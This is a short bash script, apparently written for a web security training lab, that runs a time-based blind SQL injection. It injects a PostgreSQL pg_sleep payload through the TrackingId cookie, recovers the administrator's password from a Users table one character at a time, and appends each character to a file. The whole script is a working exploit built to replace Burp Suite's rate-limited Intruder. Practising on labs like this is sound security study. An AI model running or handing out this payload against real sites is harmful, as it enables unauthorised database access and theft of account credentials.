#!/bin/bash
# Wrote this script because Burp Suite CE's Intruder feature is rate-limited

# specify URL with first arg
URL="$1"
CHARLIST="abcdefghijklmnopqrstuvwxyz0123456789"
i=1
response="200"
while [ $i -le 30 ]; do
    j=0
    char='a'
    do_while=true
    # do request while response not server error and not end of CHARLIST
    while ($do_while || ((j < 36))); do
        do_while=false
        char=${CHARLIST:$j:1}
        exploit="'%3BSELECT+CASE+WHEN+(SUBSTRING((SELECT+password+from+Users+WHERE+username='administrator'),$i,1)='$char')+THEN+pg_sleep(3)+END--"
        echo "curling $i,$char"
        # -w %{response_code} means only outputs HTTP response code from the request
        # put exploit in TrackingId cookie
        # measure time curl takes
        t_before=$(date +%s)
        response=$(curl -s -o /dev/null -w '%{response_code}' -b "TrackingId=$exploit" "$URL")
        t_after=$(date +%s)
        t_diff=$(("t_after-t_before"))
        echo "$t_diff"
        if (( t_after - t_before > 2)); then
            # sleep executed, successfully cracked a char in the password
            echo "CRACKED:$i:$char"
            # get out of inner while loop
            break
        fi
        if (( "$response" == "200" )); then
            ((j++))
        fi
    done
    printf %s "$char" >> "$2"
    ((i++))
done
